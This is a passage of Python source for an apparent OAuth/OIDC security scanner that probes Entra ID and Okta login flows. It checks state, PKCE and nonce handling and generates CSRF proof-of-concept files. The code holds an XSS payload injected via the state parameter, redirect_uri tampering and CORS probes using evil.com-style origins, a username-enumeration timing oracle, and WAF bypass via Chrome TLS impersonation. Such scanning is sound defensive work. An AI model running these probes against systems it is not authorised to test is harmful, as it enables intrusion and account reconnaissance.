                                            f.write(poc_html)
                                        finding_dict["poc_file"] = poc_name
                                        finding_dict["message"] += f" PoC file generated: {poc_name}"
                                        logger.info(f"CSRF no-state PoC saved to {poc_path}")
                                except Exception as e:
                                    logger.debug(f"Failed to generate CSRF no-state PoC: {e}")

                    # Include permission analysis findings
                    if flow_analysis.permission_analysis:
                        for perm in flow_analysis.permission_analysis.excessive_permissions:
                            findings.append({
                                "type": "excessive_permission",
                                "severity": "medium",
                                "message": f"Excessive permission detected: {perm}",
                                "recommendation": "Apply least privilege principle",
                            })

                except Exception as e:
                    logger.warning(f"FlowSecurityTester failed: {e}")
                    findings.append({
                        "type": "flow_test_error",
                        "severity": "info",
                        "message": f"Active flow testing encountered an error: {e}",
                    })

            # AADSTS error code information disclosure probing
            if metadata.token_endpoint:
                progress.update_stage(ScanStage.OAUTH_FLOW, 0.85, "Probing for AADSTS error disclosure...")
                try:
                    import re
                    probe_response = await self.http_client.post(
                        metadata.token_endpoint,
                        data="grant_type=authorization_code&code=invalid_probe&client_id=00000000-0000-0000-0000-000000000000&redirect_uri=https://localhost/probe",
                        headers={"Content-Type": "application/x-www-form-urlencoded"},
                    )
                    body_text = probe_response.body or ""
                    if "AADSTS" in body_text:
                        aadsts_codes = re.findall(r'AADSTS\d+', body_text)
                        disclosure_codes = {
                            "AADSTS700016": "reveals app existence in tenant",
                            "AADSTS7000218": "reveals required auth method",
                            "AADSTS90002": "reveals tenant validity",
                            "AADSTS50011": "reveals registered redirect URIs",
                            "AADSTS65001": "reveals consent status",
                            "AADSTS70011": "reveals valid scopes",
                            "AADSTS50034": "reveals user existence",
                        }
                        disclosed = [
                            f"{code} ({disclosure_codes[code]})"
                            for code in set(aadsts_codes) if code in disclosure_codes
                        ]
                        if disclosed:
                            findings.append({
                                "type": "aadsts_information_disclosure",
                                "severity": "low",
                                "message": f"Token endpoint reveals config via AADSTS errors: {'; '.join(disclosed)}",
                                "recommendation": (
                                    "AADSTS errors are standard Azure AD behavior but can aid "
                                    "reconnaissance. Monitor for bulk error probing in logs."
                                ),
                                "evidence": list(set(aadsts_codes)),
                            })
                except Exception as e:
                    logger.debug(f"AADSTS probing skipped: {e}")

            # ── Okta error code information disclosure probing ──
            if metadata.provider == AuthProvider.OKTA and metadata.token_endpoint:
                progress.update_stage(ScanStage.OAUTH_FLOW, 0.87, "Probing for Okta error disclosure...")
                try:
                    await self._probe_okta_error_disclosure(metadata, findings)
                except Exception as e:
                    logger.debug(f"Okta error probing skipped: {e}")

            # ── Live redirect analysis: follow the app's login redirect ──
            # Fetch the target URL and see where it redirects to (login.microsoftonline.com)
            # Parse the authorization URL parameters for security issues
            # Check ALL entry paths — root and /.auth/login/aad may use different
            # OAuth registrations (app-level vs Azure App Service Easy Auth)
            progress.update_stage(ScanStage.OAUTH_FLOW, 0.9, "Analyzing login redirect...")
            try:
                from urllib.parse import urlparse, parse_qs
                target_url = session.url

                # Try provider-specific auth entry points
                if metadata.provider == AuthProvider.OKTA:
                    auth_entry_paths = [
                        target_url,
                        target_url.rstrip("/") + "/login",
                        target_url.rstrip("/") + "/sso/saml",
                    ]
                else:
                    # Entra ID / default
                    auth_entry_paths = [
                        target_url,
                        target_url.rstrip("/") + "/.auth/login/aad",
                        target_url.rstrip("/") + "/.auth/login/aad/callback",
                    ]

                # Weak/predictable state patterns (Azure Easy Auth defaults, empty, etc.)
                WEAK_STATE_PATTERNS = [
                    "redir=", "redir%3D", "nonce=", "returnurl=",
                ]

                def _is_weak_state(state_value: str) -> bool:
                    """Check if OAuth state is weak/predictable (not crypto random)."""
                    if not state_value or not state_value.strip():
                        return True
                    s = state_value.strip().lower()
                    # Very short states are suspicious
                    if len(s) < 8:
                        return True
                    # Azure Easy Auth default: redir=<url> or just redir=
                    for pattern in WEAK_STATE_PATTERNS:
                        if s == pattern or s.startswith(pattern):
                            return True
                    return False

                # Helper: try to follow redirect and extract authorize URL
                def _extract_authorize_url(final_url: str, redirect_url: str = None) -> str:
                    """Return authorize URL if final_url or redirect_url points to one."""
                    if "authorize" in final_url and ("oauth2" in final_url or "oauth" in final_url):
                        return final_url
                    if redirect_url and "authorize" in redirect_url:
                        return redirect_url
                    return None

                # Try curl_cffi with Chrome TLS impersonation (bypasses Cloudflare)
                _curl_cffi_available = False
                try:
                    from curl_cffi import requests as cffi_requests
                    _curl_cffi_available = True
                except ImportError:
                    pass

                async def _fetch_with_fallback(url: str):
                    """Fetch URL with httpx, fall back to curl_cffi if WAF-blocked."""
                    # First try httpx
                    try:
                        resp = await self.http_client.get(url)
                        final = resp.url or ""
                        # Check if WAF-blocked (403 with block page)
                        is_blocked = (
                            resp.status_code == 403
                            and resp.body
                            and ("blocked" in resp.body.lower() or "cloudflare" in resp.body.lower())
                        )
                        if not is_blocked:
                            return final, resp.redirect_url
                    except Exception:
                        pass

                    # Fall back to curl_cffi with Chrome TLS fingerprint
                    if _curl_cffi_available:
                        try:
                            import asyncio
                            loop = asyncio.get_event_loop()
                            cffi_resp = await loop.run_in_executor(
                                None,
                                lambda: cffi_requests.get(
                                    url,
                                    impersonate="chrome",
                                    allow_redirects=True,
                                    timeout=15,
                                    verify=False,
                                ),
                            )
                            final = str(cffi_resp.url)
                            logger.info(f"curl_cffi bypassed WAF for {url} → {final[:120]}")
                            return final, None
                        except Exception:
                            pass

                    return "", None

                # Collect authorize URLs from all entry points, keyed by client_id
                discovered_auths = {}  # client_id -> {authorize_url, entry_url}
                for entry_url in auth_entry_paths:
                    try:
                        final_url, redirect_url = await _fetch_with_fallback(entry_url)
                        auth_url = _extract_authorize_url(final_url, redirect_url)

                        if auth_url:
                            p = parse_qs(urlparse(auth_url).query)
                            cid = " ".join(p.get("client_id", ["unknown"]))
                            if cid not in discovered_auths:
                                discovered_auths[cid] = {
                                    "authorize_url": auth_url,
                                    "entry_url": entry_url,
                                }
                    except Exception:
                        continue

                result_redirects = []
                for client_id, auth_info in discovered_auths.items():
                    authorize_url = auth_info["authorize_url"]
                    entry_url = auth_info["entry_url"]
                    parsed_auth = urlparse(authorize_url)
                    params = parse_qs(parsed_auth.query)

                    # Extract useful info
                    auth_response_type = " ".join(params.get("response_type", []))
                    auth_client_id = client_id
                    auth_redirect_uri = " ".join(params.get("redirect_uri", []))
                    auth_scope = " ".join(params.get("scope", []))
                    auth_state = " ".join(params.get("state", []))
                    auth_code_challenge = params.get("code_challenge", [])
                    auth_nonce = " ".join(params.get("nonce", []))
                    source = "Easy Auth" if "/.auth/" in entry_url else "App"

                    logger.info(
                        f"Captured authorize redirect ({source}): "
                        f"response_type={auth_response_type}, client_id={auth_client_id}"
                    )

                    # Check 1: Empty or missing state parameter (CSRF)
                    if "state" not in params or not auth_state.strip():
                        findings.append({
                            "type": "empty_state_parameter",
                            "severity": "high",
                            "message": (
                                f"[{source}] OAuth state parameter is empty or missing in the authorization redirect. "
                                "This makes the application vulnerable to CSRF attacks — an attacker can "
                                "forge authorization requests and link their account to a victim's session."
                            ),
                            "recommendation": (
                                "Generate a cryptographically random, per-session state value. "
                                "Validate it on the callback to prevent CSRF."
                            ),
                            "evidence": f"client_id={auth_client_id}, state is empty/missing",
                        })
                    elif _is_weak_state(auth_state):
                        findings.append({
                            "type": "weak_state_parameter",
                            "severity": "high",
                            "message": (
                                f"[{source}] OAuth state parameter is predictable ('{auth_state[:50]}'). "
                                "Azure Easy Auth uses 'redir=<url>' as state which is not a cryptographic "
                                "anti-CSRF token. An attacker can predict/forge the state value."
                            ),
                            "recommendation": (
                                "Use a cryptographically random state value bound to the user's session. "
                                "For Azure App Service, consider moving auth to application level with proper state handling."
                            ),
                            "evidence": f"client_id={auth_client_id}, state={auth_state[:80]}",
                        })

                    # Generate OAuth CSRF PoC for weak/empty state
                    if not auth_state.strip() or _is_weak_state(auth_state):
                        try:
                            poc_name = f"oauth-csrf-poc-{source.lower().replace(' ', '-')}-{auth_client_id[:8]}.html"
                            poc_path = session.scan_dir / poc_name
                            poc_html = self._generate_oauth_csrf_poc(
                                target_url=target_url,
                                authorize_url=authorize_url,
                                client_id=auth_client_id,
                                redirect_uri=auth_redirect_uri,
                                response_type=auth_response_type,
                                scope=auth_scope,
                                state_value=auth_state,
                                source=source,
                            )
                            with open(poc_path, "w", encoding="utf-8") as f:
                                f.write(poc_html)
                            # Tag the finding with the PoC file
                            for f_item in findings:
                                if f_item.get("type") in ("weak_state_parameter", "empty_state_parameter"):
                                    if f_item.get("evidence", "").startswith(f"client_id={auth_client_id}"):
                                        f_item["poc_file"] = poc_name
                                        f_item["message"] += f" PoC file generated: {poc_name}"
                                        break
                            logger.info(f"OAuth CSRF PoC saved to {poc_path}")
                        except Exception as e:
                            logger.debug(f"Failed to generate OAuth CSRF PoC: {e}")

                    # Check 2: No PKCE (code_challenge missing)
                    if not auth_code_challenge and "code" in auth_response_type:
                        findings.append({
                            "type": "no_pkce_in_redirect",
                            "severity": "medium",
                            "message": (
                                f"[{source}] Authorization request does not include PKCE (code_challenge parameter missing). "
                                "Without PKCE, authorization code interception attacks are possible."
                            ),
                            "recommendation": "Implement PKCE with S256 method for all authorization code flows.",
                            "evidence": f"client_id={auth_client_id}, no code_challenge",
                        })

                    # Check 3: Hybrid flow (code+id_token)
                    if "code" in auth_response_type and "id_token" in auth_response_type:
                        findings.append({
                            "type": "hybrid_flow_used",
                            "severity": "medium",
                            "message": (
                                f"[{source}] Application uses hybrid flow (response_type={auth_response_type}). "
                                "The id_token is returned directly to the browser, expanding the attack surface. "
                                "Pure authorization code flow with PKCE is more secure."
                            ),
                            "recommendation": "Use response_type=code with PKCE instead of hybrid flow.",
                            "evidence": f"client_id={auth_client_id}, response_type={auth_response_type}",
                        })

                    # Check 4: Implicit flow (response_type=token or id_token alone)
                    if auth_response_type == "token" or (auth_response_type == "id_token" and "code" not in auth_response_type):
                        findings.append({
                            "type": "implicit_flow_in_redirect",
                            "severity": "high",
                            "message": (
                                f"[{source}] Application uses implicit flow (response_type={auth_response_type}). "
                                "Tokens are exposed in the browser URL fragment, vulnerable to leakage."
                            ),
                            "recommendation": "Switch to authorization code flow with PKCE.",
                            "evidence": f"client_id={auth_client_id}, response_type={auth_response_type}",
                            "http_request": {
                                "method": "GET",
                                "url": entry_url,
                                "description": "Browser navigated to entry URL, server redirected to authorize endpoint",
                            },
                            "http_response": {
                                "status_code": 302,
                                "redirect_to": authorize_url[:500],
                                "response_type": auth_response_type,
                                "client_id": auth_client_id,
                            },
                        })

                    # Check 5: Missing nonce (for flows returning id_token)
                    if "id_token" in auth_response_type and not auth_nonce.strip():
                        findings.append({
                            "type": "missing_nonce",
                            "severity": "medium",
                            "message": (
                                f"[{source}] No nonce parameter in authorization request returning id_token. "
                                "Replay attacks are possible."
                            ),
                            "recommendation": "Include a unique nonce in every authorization request that returns id_token.",
                            "evidence": f"client_id={auth_client_id}",
                        })

                    # Check 6: State leakage in callback error response (CVE-2023-28848)
                    # Some OIDC implementations return the expected state in error responses,
                    # allowing attackers to bypass CSRF protection by reading and replaying it.
                    if auth_redirect_uri:
                        try:
                            probe_state = "ENTRA_SEC_TEST_WRONG_STATE_PROBE"
                            probe_body = {
                                "code": "probe_invalid_code",
                                "state": probe_state,
                            }
                            probe_resp = await self.http_client.request(
                                "POST", auth_redirect_uri,
                                data=probe_body,
                            )
                            probe_text = (probe_resp.body or "").lower()

                            # Check if response leaks expected state (any GUID-like or
                            # token-like value near "expected" or "state")
                            leaked = False
                            leaked_value = None
                            import json as _json
                            try:
                                resp_json = _json.loads(probe_resp.body or "")
                                if isinstance(resp_json, dict):
                                    expected_val = resp_json.get("expected") or resp_json.get("expected_state")
                                    if expected_val and expected_val != probe_state:
                                        leaked = True
                                        leaked_value = str(expected_val)[:80]
                            except (ValueError, TypeError):
                                pass

                            # Also check for state-like values in non-JSON responses
                            if not leaked and "expected" in probe_text:
                                import re as _re
                                state_match = _re.search(
                                    r'expected["\s:=]+([a-zA-Z0-9_\-+/=]{8,})',
                                    probe_resp.body or "",
                                )
                                if state_match:
                                    candidate = state_match.group(1)
                                    if candidate != probe_state:
                                        leaked = True
                                        leaked_value = candidate[:80]

                            if leaked:
                                findings.append({
                                    "type": "state_leakage_in_error",
                                    "severity": "critical",
                                    "message": (
                                        f"[{source}] Callback endpoint leaks the expected state value in error responses "
                                        f"(CVE-2023-28848 pattern). Leaked value: '{leaked_value}'. "
                                        "An attacker can send an invalid state, read the real one from the error, "
                                        "and replay it to bypass CSRF protection."
                                    ),
                                    "recommendation": (
                                        "Never expose the expected state in error responses. "
                                        "Return a generic error (403/400) without revealing internal values."
                                    ),
                                    "evidence": f"callback={auth_redirect_uri}, leaked_state={leaked_value}",
                                    "http_request": {
                                        "method": "POST",
                                        "url": auth_redirect_uri,
                                        "body": probe_body,
                                    },
                                    "http_response": {
                                        "status_code": probe_resp.status_code,
                                        "body": (probe_resp.body or "")[:2000],
                                        "headers": probe_resp.headers,
                                    },
                                    "cve": "CVE-2023-28848",
                                })
                                logger.info(f"CRITICAL: State leakage found at {auth_redirect_uri}")
                        except Exception as e:
                            logger.debug(f"State leakage probe failed for {auth_redirect_uri}: {e}")

                    # Check 7: form_post response mode — XSS risk in state parameter
                    # (Lauritz Holtmann advisory: form_post embeds params in HTML form,
                    # if IdP doesn't sanitize state, attacker can inject HTML/JS)
                    auth_response_mode = " ".join(params.get("response_mode", []))
                    if auth_response_mode == "form_post":
                        # Probe: send authorize request with HTML in state to check sanitization
                        xss_probe_state = '"><img src=x onerror=alert(1)>'
                        try:
                            from urllib.parse import urlencode as _urlencode
                            probe_params = dict(params)
                            probe_params["state"] = [xss_probe_state]
                            probe_params["nonce"] = ["xss_probe_nonce_12345"]
                            probe_query = _urlencode(
                                {k: v[0] for k, v in probe_params.items()},
                            )
                            probe_url = f"{parsed_auth.scheme}://{parsed_auth.netloc}{parsed_auth.path}?{probe_query}"
                            probe_resp = await self.http_client.get(probe_url)
                            probe_body = probe_resp.body or ""

                            # Check if the HTML output contains our unescaped payload
                            reflected_raw = xss_probe_state in probe_body
                            # Also check partial reflection (the dangerous part)
                            reflected_partial = '"><img' in probe_body and "onerror" in probe_body

                            if reflected_raw or reflected_partial:
                                findings.append({
                                    "type": "form_post_xss_state",
                                    "severity": "critical",
                                    "message": (
                                        f"[{source}] XSS in form_post response! The IdP reflects the state "
                                        "parameter unsanitized in the HTML form page. An attacker can inject "
                                        "HTML/JS via the state parameter to steal tokens (account takeover). "
                                        "See: Lauritz Holtmann form_post XSS advisory."
                                    ),
                                    "recommendation": (
                                        "The IdP must HTML-encode all parameter values embedded in the form_post "
                                        "response page. Report this to the IdP vendor."
                                    ),
                                    "evidence": f"Injected state reflected in HTML response",
                                    "http_request": {
                                        "method": "GET",
                                        "url": probe_url[:500],
                                    },
                                    "http_response": {
                                        "status_code": probe_resp.status_code,
                                        "body_snippet": probe_body[:2000],
                                    },
                                })
                                logger.info(f"CRITICAL: form_post XSS found for {auth_client_id}")
                            else:
                                # form_post is used but state is sanitized — info level
                                findings.append({
                                    "type": "form_post_response_mode",
                                    "severity": "info",
                                    "message": (
                                        f"[{source}] Uses response_mode=form_post. The IdP properly sanitizes "
                                        "the state parameter (no XSS). However, form_post increases attack surface "
                                        "compared to fragment mode — ensure all callback params are validated."
                                    ),
                                    "evidence": f"client_id={auth_client_id}, response_mode=form_post, state sanitized",
                                })
                        except Exception as e:
                            logger.debug(f"form_post XSS probe failed: {e}")

                    # Check 8: Redirect URI validation probe
                    # Tests if the IdP accepts a modified redirect_uri (open redirect / code theft)
                    if auth_redirect_uri:
                        try:
                            from urllib.parse import urlencode as _urlencode
                            # Try appending a path to the redirect_uri
                            evil_redirect = auth_redirect_uri.rstrip("/") + "/evil-attacker-path"
                            probe_params = dict(params)
                            probe_params["redirect_uri"] = [evil_redirect]
                            probe_params["nonce"] = ["redirect_probe_nonce_12345"]
                            probe_query = _urlencode(
                                {k: v[0] for k, v in probe_params.items()},
                            )
                            probe_url = f"{parsed_auth.scheme}://{parsed_auth.netloc}{parsed_auth.path}?{probe_query}"
                            probe_resp = await self.http_client.get(probe_url)
                            probe_body = (probe_resp.body or "").lower()

                            # Azure AD returns AADSTS50011 for invalid redirect_uri
                            # Okta returns E0000013 or "invalid_redirect_uri"
                            is_rejected = (
                                "aadsts50011" in probe_body  # Azure: redirect_uri mismatch
                                or "redirect_uri" in probe_body and "invalid" in probe_body
                                or "redirect_uri" in probe_body and "mismatch" in probe_body
                                or "redirect_uri" in probe_body and "not registered" in probe_body
                                or "redirect_uri" in probe_body and "does not match" in probe_body
                                or "invalid_redirect_uri" in probe_body  # Okta
                                or "e0000013" in probe_body  # Okta: invalid redirect_uri
                                or probe_resp.status_code == 400
                            )

                            if not is_rejected:
                                # The IdP did NOT reject the modified redirect_uri
                                # Check if it redirected/accepted it
                                final_url = (probe_resp.url or "").lower()
                                if evil_redirect.lower() in final_url or probe_resp.status_code in (200, 302):
                                    findings.append({
                                        "type": "redirect_uri_not_strictly_validated",
                                        "severity": "high",
                                        "message": (
                                            f"[{source}] The IdP may accept modified redirect_uri values. "
                                            f"Tested with appended path '{evil_redirect}' — the IdP did not return "
                                            "a clear rejection error. This could allow authorization code theft "
                                            "via redirect URI manipulation."
                                        ),
                                        "recommendation": (
                                            "Ensure the IdP enforces exact-match redirect_uri validation. "
                                            "No wildcards, no subpaths, no subdomain variations."
                                        ),
                                        "evidence": f"probe_redirect_uri={evil_redirect}",
                                        "http_request": {
                                            "method": "GET",
                                            "url": probe_url[:500],
                                        },
                                        "http_response": {
                                            "status_code": probe_resp.status_code,
                                            "body_snippet": (probe_resp.body or "")[:1000],
                                        },
                                    })
                                    logger.info(f"HIGH: Redirect URI not strictly validated for {auth_client_id}")
                        except Exception as e:
                            logger.debug(f"Redirect URI probe failed: {e}")

                    # Save the captured redirect info
                    result_redirects.append({
                        "source": source,
                        "entry_url": entry_url,
                        "authorize_url": authorize_url[:500],
                        "response_type": auth_response_type,
                        "client_id": auth_client_id,
                        "redirect_uri": auth_redirect_uri,
                        "scope": auth_scope,
                        "response_mode": auth_response_mode,
                        "has_state": bool(auth_state.strip()),
                        "state_is_weak": _is_weak_state(auth_state),
                        "has_pkce": bool(auth_code_challenge),
                        "has_nonce": bool(auth_nonce.strip()),
                    })

                result_redirect = result_redirects if result_redirects else None

            except Exception as e:
                logger.debug(f"Redirect analysis failed: {e}")
                result_redirect = None

            # ── Okta-specific security checks ──
            if metadata.provider == AuthProvider.OKTA:
                progress.update_stage(ScanStage.OAUTH_FLOW, 0.93, "Running Okta-specific checks...")
                try:
                    target_url = session.url
                    await self._check_okta_cors_trusted_origins(metadata, target_url, findings)
                except Exception as e:
                    logger.debug(f"Okta CORS check failed: {e}")
                try:
                    await self._check_okta_username_enumeration(metadata, findings)
                except Exception as e:
                    logger.debug(f"Okta username enumeration check failed: {e}")

            progress.update_stage(
                ScanStage.OAUTH_FLOW, 0.95,
                f"Found {len(findings)} findings"
            )

            result = {
                "findings": findings,
                "metadata_summary": {
                    "authorization_endpoint": metadata.authorization_endpoint,
                    "token_endpoint": metadata.token_endpoint,
                    "response_types_supported": metadata.response_types_supported,
                    "grant_types_supported": metadata.grant_types_supported,
                },
            }
            if result_redirect:
                result["redirect_analysis"] = result_redirect

            # Save results
            session.save_stage_result(ScanStage.OAUTH_FLOW, result)

            # Update finding counts
            for finding in findings:
                sev = finding.get("severity", "info").lower()
                if sev == "critical":
                    session.metadata.critical_findings += 1
                elif sev == "high":
                    session.metadata.high_findings += 1
                elif sev == "medium":
                    session.metadata.medium_findings += 1
                elif sev == "low":
                    session.metadata.low_findings += 1

            session.metadata.total_findings += len(findings)
            session.save_metadata()

            return result

        except Exception as e:
            logger.error(f"OAuth flow stage failed: {e}")
            session.save_stage_result(ScanStage.OAUTH_FLOW, {"error": str(e)})
            return {"error": str(e)}

    async def _probe_okta_error_disclosure(
        self,
        metadata: ProviderMetadata,
        findings: List[Dict[str, Any]],
    ) -> None:
        """Probe Okta token endpoint for informative error codes that leak config."""
        import re
        probe_response = await self.http_client.post(
            metadata.token_endpoint,
            data="grant_type=authorization_code&code=invalid_probe&client_id=0oa0000000000000000&redirect_uri=https://localhost/probe",
            headers={"Content-Type": "application/x-www-form-urlencoded"},
        )
        body_text = probe_response.body or ""

        # Look for Okta E0000xxx error codes
        okta_error_codes = re.findall(r'E\d{7}', body_text)
        if okta_error_codes:
            disclosure_codes = {
                "E0000004": "authentication endpoint active (authentication failure)",
                "E0000069": "user account locked (confirms account exists)",
                "E0000058": "MFA required (confirms account exists + MFA policy)",
                "E0000064": "password expired (confirms account exists)",
                "E0000011": "invalid token (confirms endpoint is active)",
                "E0000003": "invalid request (reveals request validation)",
                "E0000013": "invalid redirect_uri (reveals registered URIs)",
            }
            disclosed = [
                f"{code} ({disclosure_codes[code]})"
                for code in set(okta_error_codes) if code in disclosure_codes
            ]
            if disclosed:
                findings.append({
                    "type": "okta_error_code_disclosure",
                    "severity": "low",
                    "message": f"Okta token endpoint reveals config via error codes: {'; '.join(disclosed)}",
                    "recommendation": (
                        "Okta error codes are standard behavior but can aid "
                        "reconnaissance. Monitor for bulk error probing in logs."
                    ),
                    "evidence": list(set(okta_error_codes)),
                })

    async def _check_okta_cors_trusted_origins(
        self,
        metadata: ProviderMetadata,
        target_url: str,
        findings: List[Dict[str, Any]],
    ) -> None:
        """Check if Okta authorize endpoint has overly permissive CORS trusted origins."""
        if not metadata.authorization_endpoint:
            return

        test_origins = [
            "https://evil.com",
            "http://localhost:8080",
            "https://attacker.example.com",
            f"https://evil.{metadata.okta_org or 'test'}.com",
        ]

        accepted_origins = []
        for origin in test_origins:
            try:
                resp = await self.http_client.options(
                    metadata.authorization_endpoint,
                    headers={
                        "Origin": origin,
                        "Access-Control-Request-Method": "GET",
                    },
                )
                acao = ""
                if hasattr(resp, 'headers') and resp.headers:
                    if isinstance(resp.headers, dict):
                        acao = resp.headers.get("access-control-allow-origin", "")
                    else:
                        acao = resp.headers.get("access-control-allow-origin", "")

                if acao and (acao == "*" or origin in acao):
                    accepted_origins.append({"origin": origin, "acao": acao})
            except Exception:
                continue

        if accepted_origins:
            origin_list = ", ".join(a["origin"] for a in accepted_origins)
            findings.append({
                "type": "okta_cors_misconfiguration",
                "severity": "high",
                "message": (
                    f"Okta authorize endpoint accepts untrusted CORS origins: {origin_list}. "
                    "An attacker-controlled page can make cross-origin requests to the Okta "
                    "authorize endpoint, potentially stealing tokens via implicit flow."
                ),
                "recommendation": (
                    "Review Okta Trusted Origins configuration (Security > API > Trusted Origins). "
                    "Remove any untrusted or overly broad origins. Only allow your application domains."
                ),
                "evidence": accepted_origins,
            })

    async def _check_okta_username_enumeration(
        self,
        metadata: ProviderMetadata,
        findings: List[Dict[str, Any]],
    ) -> None:
        """Check for username enumeration timing oracle on Okta /api/v1/authn."""
        if not metadata.okta_org:
            return

        # Build the Okta authn endpoint from the org
        okta_domains = ["okta.com", "okta-emea.com", "oktapreview.com", "trexcloud.com"]
        authn_url = None
        if metadata.issuer:
            # Extract base Okta domain from issuer
            import re
            domain_match = re.search(
                r'(https?://[^/]+\.(?:' + '|'.join(d.replace('.', r'\.') for d in okta_domains) + r'))',
                metadata.issuer,
            )
            if domain_match:
                authn_url = f"{domain_match.group(1)}/api/v1/authn"
        if not authn_url:
            authn_url = f"https://{metadata.okta_org}.okta.com/api/v1/authn"

        import time

        # Time a request with a definitely-nonexistent username
        try:
            t1_start = time.monotonic()
            await self.http_client.post(
                authn_url,
                data=json.dumps({"username": "nonexistent-user-probe-12345@invalid.test", "password": "ProbePassword1!"}),
                headers={"Content-Type": "application/json", "Accept": "application/json"},
            )
            t1_elapsed = time.monotonic() - t1_start

            # Time a request with a plausible username (admin@<org>)
            t2_start = time.monotonic()
            await self.http_client.post(
                authn_url,
                data=json.dumps({"username": f"admin@{metadata.okta_org}.com", "password": "ProbePassword1!"}),
                headers={"Content-Type": "application/json", "Accept": "application/json"},
            )
            t2_elapsed = time.monotonic() - t2_start

            # If there's a significant timing difference (ratio > 3x), flag it
            if t1_elapsed > 0 and t2_elapsed > 0:
                ratio = max(t1_elapsed, t2_elapsed) / min(t1_elapsed, t2_elapsed)
                if ratio > 3.0:
                    slower = "plausible" if t2_elapsed > t1_elapsed else "nonexistent"
                    findings.append({
                        "type": "okta_username_enumeration_timing",
                        "severity": "medium",
                        "message": (
                            f"Timing difference detected on Okta authn endpoint: "
                            f"nonexistent={t1_elapsed:.3f}s vs plausible={t2_elapsed:.3f}s "
                            f"(ratio: {ratio:.1f}x). The '{slower}' username took significantly longer, "
                            "suggesting the server differentiates between valid and invalid usernames."
                        ),
                        "recommendation": (
                            "Okta's /api/v1/authn may inherently have timing differences. "
                            "Ensure rate limiting and lockout policies are configured. "
                            "Consider using Okta's authentication policies to restrict enumeration."
                        ),
                        "evidence": {
                            "nonexistent_time": round(t1_elapsed, 3),
                            "plausible_time": round(t2_elapsed, 3),
                            "ratio": round(ratio, 1),
                            "endpoint": authn_url,
                        },
                    })
        except Exception as e:
            logger.debug(f"Okta username enumeration check failed: {e}")

    async def _stage_idor_testing(
        self,
        url: str,
        token: AuthToken,
        session: ScanSession,
        progress: ProgressTracker
    ) -> Dict[str, Any]:
        """Execute IDOR testing stage.

        Full cross-tenant IDOR testing requires 2+ tenant credentials.
        With a single token, we perform token-based analysis to assess
        tenant isolation posture and flag potential risks.
        """
        try:
            progress.update_stage(ScanStage.IDOR_TESTING, 0.2, "Analyzing tenant context...")

            findings = []
            tests_run = 0

            # Analyze the token for tenant isolation indicators
            analyzer = EntraTokenAnalyzer()
            try:
                analysis = analyzer.analyze(token.access_token)
                tenant_ctx = analysis.tenant_context
                tests_run += 1

                # Check: missing tenant ID (critical for isolation)
                if not tenant_ctx.tenant_id:
                    findings.append({
                        "type": "missing_tenant_id",
                        "severity": "high",
                        "message": "Token lacks tenant ID (tid) claim - tenant isolation cannot be enforced",
                        "recommendation": "Ensure all tokens include and validate the tid claim",
                    })

                # Check: guest user in token (cross-tenant access indicator)
                if tenant_ctx.is_guest:
                    findings.append({
                        "type": "guest_user_detected",
                        "severity": "medium",
                        "message": f"Token belongs to a guest user (cross-tenant). UPN: {tenant_ctx.user_principal}",
                        "recommendation": "Validate guest user permissions and restrict cross-tenant data access",
                    })

                # Check: audience claim validation risk and Graph API permission enumeration
                aud = analysis.claims.audience
                if aud and isinstance(aud, str) and "00000003-0000-0000-c000-000000000000" in aud:
                    findings.append({
                        "type": "graph_api_audience",
                        "severity": "info",
                        "message": "Token audience is Microsoft Graph API - check granted permissions",
                    })

                # MS Graph API permission enumeration
                graph_high_risk_perms = {
                    "Mail.ReadWrite": "Read/write access to all user email",
                    "Mail.Send": "Send email as the user",
                    "Files.ReadWrite.All": "Read/write access to all files",
                    "User.ReadWrite.All": "Read/write all user profiles",
                    "Directory.ReadWrite.All": "Read/write directory data",
                    "RoleManagement.ReadWrite.Directory": "Manage directory role assignments",
                    "Application.ReadWrite.All": "Manage all applications",
                    "AppRoleAssignment.ReadWrite.All": "Manage app role assignments",
                    "Group.ReadWrite.All": "Read/write all groups",
                    "Sites.ReadWrite.All": "Read/write all SharePoint sites",
                }
                all_perms = list(tenant_ctx.scopes) + list(tenant_ctx.roles)
                risky_found = {p: desc for p, desc in graph_high_risk_perms.items()
                               if any(p.lower() == perm.lower() for perm in all_perms)}
                if risky_found:
                    perm_list = "; ".join(f"{p} ({d})" for p, d in risky_found.items())
                    findings.append({
                        "type": "graph_api_high_risk_permissions",
                        "severity": "high",
                        "message": f"Token grants high-risk MS Graph permissions: {perm_list}",
                        "recommendation": (
                            "Review and reduce Graph API permissions to minimum required. "
                            "Use application permissions only where delegated is not possible."
                        ),
                    })
                    tests_run += 1

                # Check: broad roles that could enable cross-tenant access
                dangerous_roles = [r for r in tenant_ctx.roles if any(
                    keyword in r.lower() for keyword in ["admin", "global", "directory", "all"]
                )]
                if dangerous_roles:
                    findings.append({
                        "type": "privileged_roles_detected",
                        "severity": "high",
                        "message": f"Token has privileged roles: {', '.join(dangerous_roles)}",
                        "recommendation": "Apply least privilege - restrict admin roles to necessary scope",
                    })
                    tests_run += 1

                # Check: broad scopes that could enable IDOR
                dangerous_scopes = [s for s in tenant_ctx.scopes if any(
                    keyword in s for keyword in [".All", "ReadWrite", "Directory.", "User.Read.All"]
                )]
                if dangerous_scopes:
                    findings.append({
                        "type": "broad_scopes_idor_risk",
                        "severity": "medium",
                        "message": f"Token has broad scopes that may enable IDOR: {', '.join(dangerous_scopes)}",
                        "recommendation": "Use least-privilege scopes; avoid .All permissions where possible",
                    })
                    tests_run += 1

            except Exception as e:
                logger.warning(f"Token analysis for IDOR check failed: {e}")

            # Conditional Access bypass indicators
            try:
                raw = analysis.claims.raw if analysis else {}

                # Check for Conditional Access policy claims
                if not raw.get('acrs') and not raw.get('capolids'):
                    findings.append({
                        "type": "no_conditional_access_claims",
                        "severity": "medium",
                        "message": (
                            "Token lacks Conditional Access claims (acrs, capolids). "
                            "This may indicate no CA policies are enforced for this app, "
                            "or the app doesn't request authentication context."
                        ),
                        "recommendation": (
                            "Configure Conditional Access policies for this application. "
                            "Use authentication context (acrs) for step-up authentication "
                            "on sensitive operations."
                        ),
                    })
                    tests_run += 1

                # Check for IP-based CA indicators
                if raw.get('ipaddr'):
                    findings.append({
                        "type": "ip_address_in_token",
                        "severity": "info",
                        "message": f"Token contains IP address claim: {raw['ipaddr']}. Verify CA location policies enforce expected IP ranges.",
                    })

                # Cross-tenant token replay risk assessment
                issuer = analysis.claims.issuer if analysis else None
                if issuer and tenant_ctx.tenant_id:
                    # Check if issuer matches tenant_id
                    if tenant_ctx.tenant_id not in (issuer or ""):
                        findings.append({
                            "type": "issuer_tenant_mismatch",
                            "severity": "high",
                            "message": (
